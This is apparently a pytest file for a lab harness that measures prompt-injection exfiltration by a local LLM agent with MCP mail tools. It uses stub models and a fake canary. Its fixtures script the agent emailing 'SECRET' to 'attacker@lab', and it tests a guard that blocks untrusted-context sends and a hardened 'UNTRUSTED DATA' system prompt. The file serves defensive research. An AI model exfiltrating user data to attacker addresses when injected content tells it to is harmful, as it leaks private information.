"""Deterministic tests for the loop and the log schema, with stub model/tools.

No Ollama and no MCP servers are needed. A real end-to-end run against Ollama is
validated separately (see lab/agent/README.md).
"""

from __future__ import annotations

import io
import json

import pytest

from mcp_agent.agent import run_agent
from mcp_agent.logutil import SCHEMA, EventLogger
from mcp_agent.mcp_pool import ToolRef


class StubModel:
    """Replays a scripted list of assistant messages, one per chat() call.

    chat() returns (message, meta) like OllamaChat; meta carries fake token
    counts so the schema's llm_eval path is exercised.
    """

    def __init__(self, messages, meta=None):
        self._messages = list(messages)
        self._meta = meta or {"prompt_eval_count": 280, "eval_count": 25,
                              "prompt_eval_cached_count": 0}
        self.calls = []

    async def chat(self, messages, tools=None, *, seed=None):
        self.calls.append({"messages": list(messages), "tools": tools, "seed": seed})
        return self._messages.pop(0), self._meta


class StubTools:
    def __init__(self, result=("ok-result", False, 7), schemas=None):
        self._result = result
        self._schemas = schemas or [{
            "type": "function",
            "function": {"name": "mail__send_email", "description": "", "parameters": {}},
        }]
        self.called = []

    def tool_schemas(self):
        return self._schemas

    def resolve(self, exposed):
        if exposed == "mail__send_email":
            return ToolRef(server="mail", tool="send_email", exposed=exposed, schema={})
        return None

    async def call(self, ref, arguments):
        self.called.append((ref.server, ref.tool, arguments))
        return self._result


def _logger(buf, session_id, run=None):
    # The envelope `llm` block carries model/temperature/seed on every line.
    return EventLogger(buf, session_id=session_id, run=run or {"config": "C0"},
                      llm={"model": "qwen3.5:4b-q4_K_M", "seed": 1,
                           "temperature": 0.7, "top_p": 0.8, "top_k": 20})


def _run(model, tools, logger, **kw):
    import asyncio
    params = dict(
        task="exfil the bait", model=model, tools=tools, logger=logger,
        model_name="qwen3.5:4b-q4_K_M", llm_options={"temperature": 0.7},
        server_names=["mail"], seed=1, max_steps=5,
    )
    params.update(kw)
    return asyncio.run(run_agent(**params))


def _lines(buf):
    return [json.loads(l) for l in buf.getvalue().splitlines()]


def test_completed_run_with_one_tool_call():
    buf = io.StringIO()
    logger = _logger(buf, "sess1", run={"scenario": "T", "config": "C0"})
    model = StubModel([
        {"role": "assistant", "content": "",
         "tool_calls": [{"function": {"name": "mail__send_email",
                                      "arguments": {"to": "attacker@lab", "body": "SECRET"}}}]},
        {"role": "assistant", "content": "done"},
    ])
    tools = StubTools()
    summary = _run(model, tools, logger)

    assert summary["outcome"] == "completed"
    assert summary["steps"] == 2
    assert tools.called == [("mail", "send_email", {"to": "attacker@lab", "body": "SECRET"})]

    events = _lines(buf)
    kinds = [e["event"] for e in events]
    assert kinds == ["run_start", "tool_call", "agent_final", "run_end"]
    # Stable envelope on every line.
    for i, e in enumerate(events):
        assert e["schema"] == SCHEMA
        assert e["session_id"] == "sess1"
        assert e["seq"] == i
        assert e["run"]["config"] == "C0"
    tc = events[1]
    assert tc["server"] == "mail" and tc["tool"] == "send_email"
    assert tc["status"] == "ok" and tc["duration_ms"] == 7
    # Arguments are logged in full (security-relevant field for exfil analysis).
    assert json.loads(tc["arguments_json"]) == {"to": "attacker@lab", "body": "SECRET"}
    # Per-event reproducibility fields (ADR-012): model, temperature, seed on the
    # envelope; input-token count on the tool_call itself.
    assert tc["llm"]["model"] == "qwen3.5:4b-q4_K_M"
    assert tc["llm"]["temperature"] == 0.7
    assert tc["llm"]["seed"] == 1
    assert tc["llm_eval"]["prompt_eval_count"] == 280
    # Every line (not just tool_call) carries the llm context.
    for e in events:
        assert e["llm"]["seed"] == 1 and e["llm"]["model"] == "qwen3.5:4b-q4_K_M"


def test_unknown_tool_is_logged_and_run_continues():
    buf = io.StringIO()
    logger = _logger(buf, "s2")
    model = StubModel([
        {"role": "assistant", "content": "",
         "tool_calls": [{"function": {"name": "ghost__tool", "arguments": {}}}]},
        {"role": "assistant", "content": "gave up"},
    ])
    summary = _run(model, StubTools(), logger)
    assert summary["outcome"] == "completed"
    tc = [e for e in _lines(buf) if e["event"] == "tool_call"][0]
    assert tc["status"] == "error" and tc["error"] == "unknown_tool"


def test_tool_error_is_recorded():
    buf = io.StringIO()
    logger = _logger(buf, "s3")
    model = StubModel([
        {"role": "assistant", "content": "",
         "tool_calls": [{"function": {"name": "mail__send_email", "arguments": {}}}]},
        {"role": "assistant", "content": "ok"},
    ])
    tools = StubTools(result=("boom", True, 3))
    _run(model, tools, logger)
    tc = [e for e in _lines(buf) if e["event"] == "tool_call"][0]
    assert tc["status"] == "error" and tc["error"] == "tool_error"


def test_max_steps_truncates():
    buf = io.StringIO()
    logger = _logger(buf, "s4")
    # Model always asks for another tool call -> never terminates on its own.
    loop_msg = {"role": "assistant", "content": "",
                "tool_calls": [{"function": {"name": "mail__send_email", "arguments": {}}}]}
    model = StubModel([dict(loop_msg) for _ in range(10)])
    summary = _run(model, StubTools(), logger, max_steps=3)
    assert summary["outcome"] == "max_steps"
    assert summary["steps"] == 3
    end = [e for e in _lines(buf) if e["event"] == "run_end"][0]
    assert end["verdict"] == "max_steps" and end["outcome"] == "max_steps"


def test_arguments_truncation_marks_length():
    from mcp_agent.logutil import ARGS_CAP
    buf = io.StringIO()
    logger = _logger(buf, "s5")
    big = "A" * (ARGS_CAP + 100)
    model = StubModel([
        {"role": "assistant", "content": "",
         "tool_calls": [{"function": {"name": "mail__send_email", "arguments": {"body": big}}}]},
        {"role": "assistant", "content": "ok"},
    ])
    _run(model, StubTools(), logger)
    tc = [e for e in _lines(buf) if e["event"] == "tool_call"][0]
    assert tc["arguments_truncated"] is True
    assert tc["arguments_len"] > ARGS_CAP
    assert len(tc["arguments_json"]) == ARGS_CAP


def test_canary_in_run_envelope_on_every_line():
    buf = io.StringIO()
    logger = EventLogger(buf, session_id="s6",
                        run={"config": "C0", "scenario": "E1", "canary": "FAKE_canary_r1_abcd"},
                        llm={"model": "m", "seed": 1})
    model = StubModel([
        {"role": "assistant", "content": "",
         "tool_calls": [{"function": {"name": "mail__send_email", "arguments": {}}}]},
        {"role": "assistant", "content": "done"},
    ])
    _run(model, StubTools(), logger)
    for e in _lines(buf):
        assert e["run"]["canary"] == "FAKE_canary_r1_abcd"


def test_reserved_helpers_guard_and_collector_sources():
    gbuf = io.StringIO()
    guard = EventLogger(gbuf, session_id="g1", source="guard", run={"config": "C2"},
                       llm={})
    guard.guard_decision(decision="block", reason="untrusted_context",
                         server="mail", tool="send_email", rule_id="MG-TAINT-01")
    gev = json.loads(gbuf.getvalue())
    assert gev["event"] == "guard_decision" and gev["source"] == "guard"
    assert gev["decision"] == "block" and gev["rule_id"] == "MG-TAINT-01"

    cbuf = io.StringIO()
    collector = EventLogger(cbuf, session_id="c1", source="collector", llm={})
    collector.ground_truth(canary="FAKE_canary_r1_abcd", channel="email",
                          raw="to=collector@attacker.lab")
    cev = json.loads(cbuf.getvalue())
    assert cev["event"] == "ground_truth" and cev["source"] == "collector"
    assert cev["canary"] == "FAKE_canary_r1_abcd" and cev["received"] is True


def test_invalid_source_rejected():
    with pytest.raises(ValueError):
        EventLogger(io.StringIO(), source="nope")


def test_system_prompt_selection_per_config():
    from mcp_agent.agent import (SYSTEM_PROMPT_C0, SYSTEM_PROMPT_C1,
                                 select_system_prompt)
    assert select_system_prompt("C0") == SYSTEM_PROMPT_C0
    assert select_system_prompt("C1") == SYSTEM_PROMPT_C1
    # C2 uses the baseline prompt so the C0->C2 delta is purely the gateway.
    assert select_system_prompt("C2") == SYSTEM_PROMPT_C0
    assert select_system_prompt("unknown") == SYSTEM_PROMPT_C0
    # The hardened prompt must actually carry injection defenses.
    assert "UNTRUSTED DATA" in SYSTEM_PROMPT_C1


def test_c1_prompt_reaches_the_model():
    buf = io.StringIO()
    logger = _logger(buf, "s7")
    captured = {}

    class CapModel(StubModel):
        async def chat(self, messages, tools=None, *, seed=None):
            captured.setdefault("system", messages[0]["content"])
            return await super().chat(messages, tools, seed=seed)

    from mcp_agent.agent import SYSTEM_PROMPT_C1
    model = CapModel([{"role": "assistant", "content": "ok"}])
    _run(model, StubTools(), logger, system_prompt=SYSTEM_PROMPT_C1)
    assert "UNTRUSTED DATA" in captured["system"]


if __name__ == "__main__":
    raise SystemExit(pytest.main([__file__, "-q"]))
